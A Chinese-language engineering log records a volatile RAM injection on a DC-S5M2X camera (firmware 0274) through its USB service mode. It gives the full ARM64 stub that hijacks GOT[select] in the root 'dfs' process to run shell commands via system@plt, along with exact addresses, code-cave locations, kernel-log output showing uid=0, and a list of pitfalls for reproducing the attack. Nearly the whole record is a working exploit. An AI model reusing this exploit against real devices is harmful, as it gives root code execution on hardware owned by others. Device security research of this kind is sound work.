# DC-S5M2X `0274` 真机纯 RAM 注入实测记录（2026-12-31）

本文件记录在国行 **DC-S5M2X / 固件 V2.7（`0274`）** 上，仅通过 USB 服务模式
（`04da:fffe` → Windows `COM12`）完成的纯 RAM 实测。**全程不写 flash / EEPROM / eMMC，
断电重启即完全恢复原厂状态。**

## 1. 结果摘要

| 步骤 | 结果 |
|---|---|
| `hj.py identity` | `DC-S5M2X 0274 confirmed` |
| `hj.py status` / `dmesg` / `modules` | 只读抓取，存 `captures/`；`WAIT_FNPTR` 为原厂值，无线驱动是厂商 `sdd`（非 `ath10k`），无 `wlan.ko` |
| `dump_dfs.py` 导出 `dfs` 进程 ELF | 修复 ELF 程序头解析 bug 后成功：`captures/dfs-s5m2x.bin`（479,916 B，pid 114） |
| **Gate A：`eq` 真机写入** | `ramwrite.py probe` 在 dfs 头页物理别名 `0x10d3862a8` 写 `0x5a5a5a5aa5a5a5a5` → 回读一致 → 写回原值；`eq` 在 `0274` 上可用 |
| **Gate B：执行权** | 篡改 `dfs` 的 `GOT[select]` 指向 text 末尾零填充代码洞中的桩，桩成功执行；最终以 `dfs` 身份（`uid=0 gid=0`）通过 `system@plt` 执行 shell 命令并在内核日志写出 `NOVA_OK` |

## 2. `dfs` 进程画像（按本次 dump 结果）

- ELF64，text `0x400000–0x474c6c`（R+X），RW 段 `vaddr 0x484db8`，`memsz 0x131c8`。
- 单线程（65 个 task 中每个进程只有 1 条 task）；`main` 在 `0x401b80`：
  建 fd_set（三个 unix socket：`/tmp/unix_sockstream_nwa`、`_dfs_th`、`_fslib`）→
  `send` 一条 0x200 字节消息 → `select(nfds, rfds, NULL, NULL, NULL)` 无超时阻塞。
- PLT 从 `0x4016d0` 起每 `0x10` 一个桩；`GOT[select]` 在 `0x4851c8`；
  `system@plt` 在 `0x401880`。GNU_RELRO 仅覆盖 `0x484db8–0x485000`，`GOT`（`0x485000+`）可写。
- 可执行段内零填充洞：
  - `0x473a98`，88 B（太小）
  - `0x474c6c` 起 **332 B**（`0x474c6c–0x474db8`；再往后是同一页里 RW 段的数据，不是零）

## 3. 注入机制

在 `GOT[select]`（`0x4851c8`）写入桩地址 `0x474d40`。`dfs` 在空闲时阻塞在 `select`，
每当有 unix socket 事件（约每 1–3 分钟一波，一波内连续 5–9 次），循环会再次调用
`select`，从而进入桩。

桩（本机为本次开机现场生成，literal 用运行时读到的 `GOT[select]` 原值）：

```text
0x474d40  stp x0,x1,[sp,#-16]!
0x474d44  stp x2,x3,[sp,#-16]!
0x474d48  stp x29,x30,[sp,#-16]!
0x474d4c  adr x0, 0x485110        ; 计数器槽：GOT[__gmon_start__]（从未被调用）
0x474d50  ldr x1,[x0]
0x474d54  add x1,x1,#1
0x474d58  str x1,[x0]
0x474d5c  adr x0, 0x474c80        ; 命令串（192 B 槽）
0x474d60  bl 0x401880             ; system@plt
0x474d64  ldp x29,x30,[sp],#16
0x474d68  ldp x2,x3,[sp],#16
0x474d6c  ldp x0,x1,[sp],#16
0x474d70  mov x4,xzr
0x474d74  ldr x16,[pc,#0x14]      ; literal @0x474d88 = 原 GOT[select]（libc select）
0x474d78  br x16
0x474d88  .quad 原 GOT[select]
```

命令串放在 `0x474c80`（洞前段，最多到 `0x474d40`，约 190 B），示例：

```sh
(echo NOVA_OK; id) >/dev/kmsg 2>&1
```

`dmesg` 实测输出：

```text
[ 266.4044] NOVA_OK
[ 266.4204] uid=0 gid=0
[ 266.4267] sh: uname: command not found
```

即：**在 `dfs` 进程上下文获得 root shell 命令执行**。相机 `dmesg` 通过
`hj.py dmesg`（读内核 log ring）只读取回，全程未碰持久存储。

## 4. 踩过的坑（复现时注意）

1. **I-cache 行**：第一次把桩放在 `0x474c70`，与已执行代码（text 结尾 `0x474c6c`）
   共享同一条 64 B cache line，CPU 取到旧零导致 `dfs` 直接退出（计数器 = 0）。
   桩必须放在**从未执行过的整条新 cache line**（`0x474d40`）。
2. **text 页只读**：桩里 `str` 写计数不能写回 text 洞本身（`r-x`），要写到可写页
   （如 `GOT` 区 `0x485000+`）。
3. **别借会被调用的 GOT 槽**：第二次用 `GOT[accept]`（`0x4850a8`）当计数器，
   静态 bl 统计看似 0 次调用，但开机后该槽已被解析为 libc 地址，说明 `dfs`
   实际会调用 `accept`；事件一来就跳进了 `0x1` 导致 `dfs` 死掉。
   改用 `GOT[__gmon_start__]`（`0x485110`）这种真正不会被调用的槽。
4. **libc ASLR 每次开机都变**：`GOT[select]` 原值（如 `0x7fba14f368`）必须每次运行时
   现读，写进桩的 literal；不能写死。
5. **读 GOT 要在改 GOT 之前**：否则会把已改过的值（桩自身地址）当原值烧进 literal，
   桩执行后会跳回自己形成死循环。
6. **事件节奏**：空闲时 `dfs` 阻塞在 `select`，无事件就不触发；实测约每 1–3 分钟
   一拨（5–9 次连续 select 返回），命令串会被重复执行多次，需保持幂等。
7. **rootfs 精简**：`/bin/sh` 存在但 `uname` 等命令缺失；`/proc/sys/kernel/yama` 不存在
   （无 Yama ptrace 限制），`/tmp` 可写，根目录下可见 `bin dev etc home lib media mnt
   proc run sbin sys tmp usr var www`。

## 5. 边界与后续

- 该通路是**易失的**：只写 CPU3 Linux DDR，不写 flash/eMMC/EEPROM；断电重启后
  `dfs` 恢复原厂（尚未重启验证但内存中无持久化路径）。
- 尚未完成：常驻载荷 / 受控的文件传输通道（把 `owly` 等推入相机并运行）、
  QCA9377-3 的 `sdd` 驱动能力实测（Gate 1b，当前唯一生死点）。
